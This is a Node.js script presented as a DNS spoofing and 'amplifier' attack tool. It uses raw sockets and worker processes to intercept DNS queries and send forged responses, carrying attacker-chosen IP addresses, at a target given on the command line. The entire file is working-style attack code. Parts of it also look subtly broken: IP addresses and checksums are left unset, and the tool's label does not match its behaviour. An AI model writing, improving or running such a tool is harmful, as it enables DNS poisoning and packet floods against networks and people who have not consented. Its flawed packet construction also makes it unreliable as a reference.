#!/usr/bin/env node
const raw = require('raw-socket');
const fs = require('fs');
const cluster = require('cluster');
const os = require('os');
const dns = require('dns').promises;

console.log("\x1b[31m[DNSpoofer v4.2] RoflSecurity - Optimized DNS Amplifier\x1b[0m");

if (process.argv.length < 3) {
  console.log("Usage: node index.js <target> [options]");
  console.log("Target: IP or domain");
  process.exit(1);
}

let targetInput = process.argv[2];
let workers = os.cpus().length;
let customJson = null;

process.argv.forEach((arg, i) => {
  if (arg === '--workers') workers = parseInt(process.argv[i + 1]);
  if (arg === '--json') customJson = process.argv[i + 1];
});

// Resolve target (IP or domain)
async function resolveTarget() {
  const ipRegex = /^(?:[0-9]{1,3}\.){3}[0-9]{1,3}$/;
  if (ipRegex.test(targetInput)) return targetInput;

  console.log(`[+] Resolving ${targetInput}...`);
  try {
    const ips = await dns.resolve4(targetInput);
    console.log(`[+] Resolved to ${ips[0]}`);
    return ips[0];
  } catch (e) {
    console.error("[-] Failed to resolve domain");
    process.exit(1);
  }
}

// ====================== MAIN ======================
async function main() {
  const VICTIM_IP = await resolveTarget();

  // Load domains
  const domains = new Map();

  if (fs.existsSync('freeDNS.json')) {
    try {
      const data = JSON.parse(fs.readFileSync('freeDNS.json', 'utf8'));
      Object.entries(data).forEach(([d, ip]) => domains.set(d.toLowerCase().trim(), ip));
    } catch (e) {}
  }

  if (customJson && fs.existsSync(customJson)) {
    try {
      const data = JSON.parse(fs.readFileSync(customJson, 'utf8'));
      Object.entries(data).forEach(([d, ip]) => domains.set(d.toLowerCase().trim(), ip));
    } catch (e) {}
  }

  console.log(`[+] Loaded ${domains.size} domains | Target: ${VICTIM_IP}`);

  if (cluster.isPrimary) {
    console.log(`[+] Starting ${workers} workers...`);
    for (let i = 0; i < workers; i++) {
      cluster.fork();
    }
    cluster.on('exit', () => cluster.fork());
  } else {
    const socket = raw.createSocket({
      protocol: raw.Protocol.UDP,
      addressFamily: raw.AddressFamily.IPv4
    });

    socket.setOption(raw.SocketLevel.IPPROTO_IP, raw.SocketOption.IP_HDRINCL, 1);

    console.log(`\x1b[32m[Worker ${process.pid}] Ready\x1b[0m`);

    socket.on('message', (buffer, source) => {
      try {
        const srcPort = buffer.readUInt16BE(20);
        const dstPort = buffer.readUInt16BE(22);

        if (dstPort !== 53) return;

        const dnsData = buffer.slice(28);
        const txid = dnsData.readUInt16BE(0);
        const flags = dnsData.readUInt16BE(2);

        if ((flags & 0x8000) !== 0) return;

        let offset = 12;
        let domain = '';
        while (dnsData[offset] !== 0) {
          const len = dnsData[offset];
          domain += dnsData.slice(offset + 1, offset + len + 1).toString() + '.';
          offset += len + 1;
        }
        domain = domain.slice(0, -1).toLowerCase();

        const spoofIP = domains.get(domain) || "127.0.0.1";

        const response = buildResponse(dnsData, txid, spoofIP, srcPort);
        socket.send(response, 0, response.length, srcPort, VICTIM_IP);
      } catch (e) {}
    });
  }
}

function buildResponse(dnsQuery, txid, spoofIP, srcPort) {
  const packet = Buffer.alloc(512);

  packet.writeUInt8(0x45, 0);
  packet.writeUInt16BE(0, 2);
  packet.writeUInt16BE(Math.floor(Math.random() * 65535), 4);
  packet.writeUInt16BE(0x4000, 6);
  packet.writeUInt8(64, 8);
  packet.writeUInt8(17, 9);

  const udpOffset = 20;
  packet.writeUInt16BE(53, udpOffset);
  packet.writeUInt16BE(srcPort, udpOffset + 2);
  packet.writeUInt16BE(0, udpOffset + 4);
  packet.writeUInt16BE(0, udpOffset + 6);

  const dnsOffset = udpOffset + 8;
  packet.writeUInt16BE(txid, dnsOffset);
  packet.writeUInt16BE(0x8180, dnsOffset + 2);
  packet.writeUInt16BE(1, dnsOffset + 4);
  packet.writeUInt16BE(1, dnsOffset + 6);

  let pos = dnsOffset + 12;
  let qOffset = 12;
  while (dnsQuery[qOffset] !== 0) {
    const len = dnsQuery[qOffset];
    packet.writeUInt8(len, pos++);
    dnsQuery.copy(packet, pos, qOffset + 1, qOffset + len + 1);
    pos += len;
    qOffset += len + 1;
  }
  packet.writeUInt8(0, pos++);
  packet.writeUInt16BE(1, pos); pos += 2;
  packet.writeUInt16BE(1, pos); pos += 2;

  packet.writeUInt16BE(0xC00C, pos); pos += 2;
  packet.writeUInt16BE(1, pos); pos += 2;
  packet.writeUInt16BE(1, pos); pos += 2;
  packet.writeUInt32BE(300, pos); pos += 4;
  packet.writeUInt16BE(4, pos); pos += 2;

  const ipParts = spoofIP.split('.').map(Number);
  packet.writeUInt8(ipParts[0], pos++);
  packet.writeUInt8(ipParts[1], pos++);
  packet.writeUInt8(ipParts[2], pos++);
  packet.writeUInt8(ipParts[3], pos++);

  const totalLen = pos;
  packet.writeUInt16BE(totalLen, 2);
  packet.writeUInt16BE(totalLen - 20, 22);

  return packet.slice(0, totalLen);
}

main().catch(console.error);
